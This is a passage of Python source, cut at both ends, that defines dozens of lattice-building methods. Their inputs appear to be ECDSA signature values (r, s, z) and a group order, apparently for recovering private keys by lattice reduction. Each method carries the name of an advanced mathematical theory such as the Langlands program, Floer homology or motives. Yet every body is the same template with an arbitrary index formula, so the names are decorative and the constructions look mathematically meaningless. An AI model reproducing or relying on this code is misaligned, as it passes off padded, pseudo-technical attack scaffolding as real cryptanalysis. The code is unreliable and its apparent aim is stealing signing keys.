        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            fixed_point = (i * 2) % (dim // 2) + 1 if dim > 2 else i
            if fixed_point < dim and fixed_point != i:
                M[i, fixed_point] = int(delta_z * scale)
        return M

    @staticmethod
    def build_goodwillie_calculus_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            taylor = (i * (i + 1)) % (dim - 1) + 1
            if taylor < dim and taylor != i:
                M[i, taylor] = int(delta_z * scale)
        return M

    @staticmethod
    def build_factorization_homology_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            manifold = (i * 3) % (dim - 1) + 1
            if manifold < dim and manifold != i:
                M[i, manifold] = int(delta_z * scale)
        return M

    @staticmethod
    def build_topological_hochschild_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            cyclic = (i * 2) % (dim - 1) + 1
            if cyclic < dim and cyclic != i:
                M[i, cyclic] = int(delta_z * scale)
        return M

    @staticmethod
    def build_algebraic_k_theory_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            quillen = (i * 4) % (dim - 1) + 1
            if quillen < dim and quillen != i:
                M[i, quillen] = int(delta_z * scale)
        return M

    @staticmethod
    def build_witt_vectors_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        p = 2
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            ghost = (i * pow(p, i, N_val)) % (dim - 1) + 1
            if ghost < dim and ghost != i:
                M[i, ghost] = int(delta_z * scale)
        return M

    @staticmethod
    def build_lambda_rings_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            adams = (i * i) % (dim - 1) + 1
            if adams < dim and adams != i:
                M[i, adams] = int(delta_z * scale)
        return M

    @staticmethod
    def build_plethystic_algebra_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            plethysm = (i * (i + 1) * (i + 2)) % (dim - 1) + 1
            if plethysm < dim and plethysm != i:
                M[i, plethysm] = int(delta_z * scale)
        return M

    @staticmethod
    def build_schur_functors_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            partition = [i % 5, (i * 2) % 3, (i * 3) % 2]
            schur = sum(p * (idx + 1) for idx, p in enumerate(partition)) % (dim - 1) + 1
            if schur < dim and schur != i:
                M[i, schur] = int(delta_z * scale)
        return M

    @staticmethod
    def build_macdonald_polynomials_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        q, t = 2, 3
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            macdonald = (i * pow(q, i, N_val) * pow(t, i * i, N_val)) % (dim - 1) + 1
            if macdonald < dim and macdonald != i:
                M[i, macdonald] = int(delta_z * scale)
        return M

    @staticmethod
    def build_jack_polynomials_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        alpha = 2
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            jack = (i * alpha * pow(i, 2, N_val)) % (dim - 1) + 1
            if jack < dim and jack != i:
                M[i, jack] = int(delta_z * scale)
        return M

class ExtendedFinalEngines:
    @staticmethod
    def build_hall_algebra_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            extension = ((i - 1) * i // 2 + 1) % (dim - 1) + 1
            if extension < dim and extension != i:
                M[i, extension] = int(delta_z * scale)
        return M

    @staticmethod
    def build_ringel_hall_algebra_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            euler_form = (i * i - i * (i // 2)) % (dim - 1) + 1
            if euler_form < dim and euler_form != i:
                M[i, euler_form] = int(delta_z * scale)
        return M

    @staticmethod
    def build_cluster_algebra_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            mutation = (i * 3 - (i - 1) * 2) % (dim - 1) + 1
            if mutation < dim and mutation != i:
                M[i, mutation] = int(delta_z * scale)
        return M

    @staticmethod
    def build_quiver_variety_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        n_vertices = min(dim // 3, 10)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            arrow = ((i - 1) % n_vertices + 1) % (dim - 1) + 1
            if arrow < dim and arrow != i:
                M[i, arrow] = int(delta_z * scale)
        return M

    @staticmethod
    def build_nakajima_quiver_variety_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            moment_map = (i * 2) % (dim - 1) + 1
            if moment_map < dim and moment_map != i:
                M[i, moment_map] = int(delta_z * scale)
        return M

    @staticmethod
    def build_geometric_representation_theory_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            springer = (i * i) % (dim - 1) + 1
            if springer < dim and springer != i:
                M[i, springer] = int(delta_z * scale)
        return M

    @staticmethod
    def build_character_sheaves_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            fourier = (i * (dim - i)) % (dim - 1) + 1
            if fourier < dim and fourier != i:
                M[i, fourier] = int(delta_z * scale)
        return M

    @staticmethod
    def build_kazhdan_lusztig_polynomials_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            coxeter_length = (i * (i + 1) // 2) % (dim - 1) + 1
            if coxeter_length < dim and coxeter_length != i:
                M[i, coxeter_length] = int(delta_z * scale)
        return M

    @staticmethod
    def build_perverse_sheaves_category_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            bb_decomposition = (i * 3) % (dim - 1) + 1
            if bb_decomposition < dim and bb_decomposition != i:
                M[i, bb_decomposition] = int(delta_z * scale)
        return M

    @staticmethod
    def build_d_modules_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            differential_op = (i + 1) % (dim - 1) + 1
            if differential_op < dim and differential_op != i:
                M[i, differential_op] = int(delta_z * scale)
        return M

    @staticmethod
    def build_microlocal_analysis_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            fourier_integral = (i * i * 2) % (dim - 1) + 1
            if fourier_integral < dim and fourier_integral != i:
                M[i, fourier_integral] = int(delta_z * scale)
        return M

    @staticmethod
    def build_symplectic_geometry_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            hamiltonian = (i * 2) % (dim - 1) + 1
            if hamiltonian < dim and hamiltonian != i:
                M[i, hamiltonian] = int(delta_z * scale)
            if i + 1 < dim:
                M[i, i + 1] = int(delta_r * scale)
        return M

    @staticmethod
    def build_contact_geometry_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            legendrian = (i * i) % (dim - 1) + 1
            if legendrian < dim and legendrian != i:
                M[i, legendrian] = int(delta_z * scale)
        return M

    @staticmethod
    def build_gromov_witten_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            moduli = (i * (i + 1) * (i + 2)) % (dim - 1) + 1
            if moduli < dim and moduli != i:
                M[i, moduli] = int(delta_z * scale)
        return M

    @staticmethod
    def build_floer_homology_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            lagrangian = (i * 2 - 1) % (dim - 1) + 1
            if lagrangian < dim and lagrangian != i:
                M[i, lagrangian] = int(delta_z * scale)
        return M

    @staticmethod
    def build_quantum_cohomology_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            quantum_product = (i + (dim // 2)) % (dim - 1) + 1
            if quantum_product < dim and quantum_product != i:
                M[i, quantum_product] = int(delta_z * scale)
        return M

    @staticmethod
    def build_mirror_symmetry_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            hodge_mirror = (dim - i) % (dim - 1) + 1
            if hodge_mirror < dim and hodge_mirror != i:
                M[i, hodge_mirror] = int(delta_z * scale)
        return M

    @staticmethod
    def build_toric_varieties_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        n_cones = min(dim // 2, 10)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            cone = ((i - 1) % n_cones + 1) % (dim - 1) + 1
            if cone < dim and cone != i:
                M[i, cone] = int(delta_z * scale)
        return M

    @staticmethod
    def build_newton_polytopes_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            face = (i * (i + 1) // 2) % (dim - 1) + 1
            if face < dim and face != i:
                M[i, face] = int(delta_z * scale)
        return M

    @staticmethod
    def build_amoebas_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            log_coords = int(math.log(i + 1) * dim / math.log(dim)) % (dim - 1) + 1
            if log_coords < dim and log_coords != i:
                M[i, log_coords] = int(delta_z * scale)
        return M

    @staticmethod
    def build_tropical_varieties_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            min_plus = (i + (i // 2)) % (dim - 1) + 1
            if min_plus < dim and min_plus != i:
                M[i, min_plus] = int(delta_z * scale)
        return M

class FinalExtendedEngines:
    @staticmethod
    def build_berkovich_spaces_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            seminorm = (i * (dim - i)) % (dim - 1) + 1
            if seminorm < dim and seminorm != i:
                M[i, seminorm] = int(delta_z * scale)
        return M

    @staticmethod
    def build_rigid_analytic_geometry_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            affinoid = (i * i) % (dim - 1) + 1
            if affinoid < dim and affinoid != i:
                M[i, affinoid] = int(delta_z * scale)
        return M

    @staticmethod
    def build_formal_schemes_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            formal_neighborhood = (i + dim // 4) % (dim - 1) + 1
            if formal_neighborhood < dim and formal_neighborhood != i:
                M[i, formal_neighborhood] = int(delta_z * scale)
        return M

    @staticmethod
    def build_adeles_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            restricted_product = (i * pow(2, i % 5 + 1, N_val)) % (dim - 1) + 1
            if restricted_product < dim and restricted_product != i:
                M[i, restricted_product] = int(delta_z * scale)
        return M

    @staticmethod
    def build_arakelov_theory_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            arithmetic_surface = (i * 3) % (dim - 1) + 1
            if arithmetic_surface < dim and arithmetic_surface != i:
                M[i, arithmetic_surface] = int(delta_z * scale)
        return M

    @staticmethod
    def build_intersection_theory_arithmetic_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            arithmetic_intersection = (i * (dim - i)) % (dim - 1) + 1
            if arithmetic_intersection < dim and arithmetic_intersection != i:
                M[i, arithmetic_intersection] = int(delta_z * scale)
        return M

    @staticmethod
    def build_grothendieck_riemann_roch_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            chern_character = (i * i) % (dim - 1) + 1
            if chern_character < dim and chern_character != i:
                M[i, chern_character] = int(delta_z * scale)
            todd_class = (i * (i + 1)) % (dim - 1) + 1
            if todd_class < dim and todd_class != i and todd_class != chern_character:
                M[i, todd_class] = int(delta_r * scale)
        return M

    @staticmethod
    def build_motives_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            pure_motive = (i * 2) % (dim - 1) + 1
            if pure_motive < dim and pure_motive != i:
                M[i, pure_motive] = int(delta_z * scale)
        return M

    @staticmethod
    def build_tannakian_categories_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            fiber_functor = (i * 3) % (dim - 1) + 1
            if fiber_functor < dim and fiber_functor != i:
                M[i, fiber_functor] = int(delta_z * scale)
        return M

    @staticmethod
    def build_galois_representations_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            frobenius = (i * pow(i, 2, N_val)) % (dim - 1) + 1
            if frobenius < dim and frobenius != i:
                M[i, frobenius] = int(delta_z * scale)
        return M

    @staticmethod
    def build_automorphic_forms_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            hecke_operator = (i * 5) % (dim - 1) + 1
            if hecke_operator < dim and hecke_operator != i:
                M[i, hecke_operator] = int(delta_z * scale)
        return M

    @staticmethod
    def build_langlands_program_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            dual_group = (dim - i) % (dim - 1) + 1
            if dual_group < dim and dual_group != i:
                M[i, dual_group] = int(delta_z * scale)
        return M

    @staticmethod
    def build_shimura_varieties_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            cm_points = (i * i * 2) % (dim - 1) + 1
            if cm_points < dim and cm_points != i:
                M[i, cm_points] = int(delta_z * scale)
        return M

    @staticmethod
    def build_hecke_characters_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            l_function = (i * 7) % (dim - 1) + 1
            if l_function < dim and l_function != i:
                M[i, l_function] = int(delta_z * scale)
        return M

    @staticmethod
    def build_artin_representations_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            character = (i * 3 + 1) % (dim - 1) + 1
            if character < dim and character != i:
                M[i, character] = int(delta_z * scale)
        return M

    @staticmethod
    def build_brauer_group_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            central_simple = (i * 4) % (dim - 1) + 1
            if central_simple < dim and central_simple != i:
                M[i, central_simple] = int(delta_z * scale)
        return M

    @staticmethod
    def build_galois_cohomology_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            cocycle = (i * (i + 1)) % (dim - 1) + 1
            if cocycle < dim and cocycle != i:
                M[i, cocycle] = int(delta_z * scale)
        return M

    @staticmethod
    def build_etale_homotopy_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            profinite_completion = (i * 2) % (dim - 1) + 1
            if profinite_completion < dim and profinite_completion != i:
                M[i, profinite_completion] = int(delta_z * scale)
        return M

    @staticmethod
    def build_anabelian_geometry_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            etale_fundamental = (i * i + 1) % (dim - 1) + 1
            if etale_fundamental < dim and etale_fundamental != i:
                M[i, etale_fundamental] = int(delta_z * scale)
        return M

    @staticmethod
    def build_motivic_galois_group_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            tannakian_dual = (dim - i) % (dim - 1) + 1
            if tannakian_dual < dim and tannakian_dual != i:
                M[i, tannakian_dual] = int(delta_z * scale)
        return M

    @staticmethod
    def build_periods_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            period = (i * int(math.pi * 1000)) % (dim - 1) + 1
            if period < dim and period != i:
                M[i, period] = int(delta_z * scale)
        return M

    @staticmethod
    def build_regulators_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            determinant = (i * int(math.e * 1000)) % (dim - 1) + 1
            if determinant < dim and determinant != i:
                M[i, determinant] = int(delta_z * scale)
        return M

    @staticmethod
    def build_special_values_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            zeta_value = (i * int(1.2020569 * 1000000)) % (dim - 1) + 1
            if zeta_value < dim and zeta_value != i:
                M[i, zeta_value] = int(delta_z * scale)
        return M

    @staticmethod
    def build_bloch_kato_conjecture_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
